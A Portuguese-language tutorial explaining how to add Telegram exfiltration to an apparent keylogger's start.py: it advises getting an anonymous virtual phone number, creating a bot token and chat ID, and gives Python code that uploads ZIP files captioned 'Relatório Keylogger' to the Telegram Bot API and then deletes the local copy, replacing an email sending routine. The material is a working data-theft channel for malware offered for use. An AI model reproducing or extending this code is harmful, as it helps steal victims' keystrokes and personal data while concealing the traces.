# Tutorial Completo: Configurando o Telegram

Este guia cobre todo o processo, desde a necessidade de um número de telefone até a configuração final no código.

## Parte 1: Requisitos Iniciais (O "Chip")

Para usar o Telegram, você precisa de uma conta válida.
1.  **Número de Telefone:** Sim, você precisa de um número de telefone válido para criar uma conta no Telegram.
    *   **Opção A (Chip Físico):** Vá a qualquer banca ou loja de operadora, compre um chip pré-pago (Vivo, Tim, Claro, etc), ative-o no seu celular e receba o SMS de confirmação.
    *   **Opção B (Número Virtual):** Existem serviços online (como SMS Activate, 5sim, etc) onde você pode "alugar" um número apenas para receber o SMS do Telegram. É mais anônimo, mas pode ser pago.
2.  **App do Telegram:** Baixe o aplicativo no seu celular ou use a versão Web no computador.
3.  **Crie a Conta:** Insira o número, receba o código SMS e finalize o cadastro.

---

## Parte 2: Criando o Bot (A "API")

No Telegram, não usamos nossa conta pessoal para enviar os arquivos via código. Criamos um "Robô" (Bot) que fará isso por nós. É gratuito e oficial.

1.  Abra o Telegram.
2.  Na barra de busca, procure por **@BotFather** (tem um selo azul de verificado).
3.  Clique em **Start** (ou Iniciar).
4.  Envie o comando: `/newbot`
5.  **Escolha um nome:** O BotFather vai pedir um nome para o bot (ex: `MeuLogBot`). Pode ser qualquer coisa.
6.  **Escolha um username:** Agora ele pede um nome de usuário **único** que deve terminar em `bot` (ex: `super_logger_999_bot`).
    *   *Se der erro, é porque o nome já existe. Tente outro.*
7.  **SUCESSO!** O BotFather vai te mandar uma mensagem com o seu **TOKEN**.
    *   O Token se parece com isso: `123456789:ABCdefGHIjklMNOpqrsTUVwxyz`
    *   🔴 **GUARDE ESSE TOKEN!** Ele é a chave da sua API.

---

## Parte 3: Descobrindo seu ID (Para onde enviar)

O Bot precisa saber para *quem* enviar os arquivos. Ele vai enviar para você.

1.  Ainda no Telegram, procure pelo seu novo bot (pelo username que você criou) e clique em **Start**.
2.  Agora, procure por outro bot chamado **@userinfobot** (ou `@getmyid_bot`).
3.  Clique em **Start** nesse bot.
4.  Ele vai responder com alguns dados. Procure pelo número do **ID** (ou `User ID`).
    *   Exemplo: `1234567890`
    *   🔴 **GUARDE ESSE NÚMERO!** Esse é o seu `CHAT_ID`.

---

## Parte 4: Configurando o Código

Agora vamos colocar o Bot para trabalhar no seu `start.py`.

### 1. Instalar biblioteca
Abra o terminal (cmd) na pasta do projeto e digite:
```bash
pip install requests
```

### 2. Editar o arquivo `start.py`
Abra o arquivo `start.py` e faça as seguintes alterações:

**A. Adicione a importação**
Lá no topo do arquivo, junto com os outros `import`:
```python
import requests
```

**B. Adicione as configurações**
Logo abaixo das configurações de email (linha 42+), adicione:
```python
# --- CONFIGURAÇÃO DO TELEGRAM ---
TELEGRAM_TOKEN = "COLE_SEU_TOKEN_AQUI"  # Ex: 123456:ABC-DEF...
TELEGRAM_CHAT_ID = "COLE_SEU_ID_AQUI"   # Ex: 1234567890
```

**C. Adicione a função de envio**
Copie e cole essa função em qualquer lugar do arquivo (pode ser antes da função `email_worker`):

```python
def send_to_telegram(zip_path):
    """Envia o arquivo ZIP para o Telegram"""
    try:
        if not os.path.exists(zip_path):
            return False
            
        # URL da API do Telegram
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendDocument"
        
        current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        caption = f"Relatório Keylogger - {current_time}"
        
        with open(zip_path, 'rb') as f:
            files = {'document': f}
            data = {'chat_id': TELEGRAM_CHAT_ID, 'caption': caption}
            
            # Envia a requisição
            response = requests.post(url, data=data, files=files)
            
        if response.status_code == 200:
            if mode == "debug":
                print("✅ Enviado para o Telegram com sucesso!")
            return True
        else:
            if mode == "debug":
                print(f"❌ Erro Telegram: {response.text}")
            return False
            
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao enviar para Telegram: {e}")
        return False
```

**D. Ativar o envio**
Procure pela função `email_worker` (linha 414).
Substitua a parte que envia o email por:

```python
# ... dentro do email_worker ...
if zip_path:
    # Tenta enviar para o Telegram
    success = send_to_telegram(zip_path)
    
    # Se enviou, apaga o ZIP
    if success:
        try:
            os.remove(zip_path)
            if mode == "debug":
                print("✅ Arquivo ZIP removido após envio")
        except:
            pass
```

---

## Resumo
1.  Compre um chip e crie conta no Telegram.
2.  Fale com o **@BotFather** para criar um bot e pegar o **TOKEN**.
3.  Fale com o **@userinfobot** para pegar seu **CHAT ID**.
4.  Coloque o Token e o ID no código `start.py`.
5.  Pronto! O bot vai te mandar os arquivos.
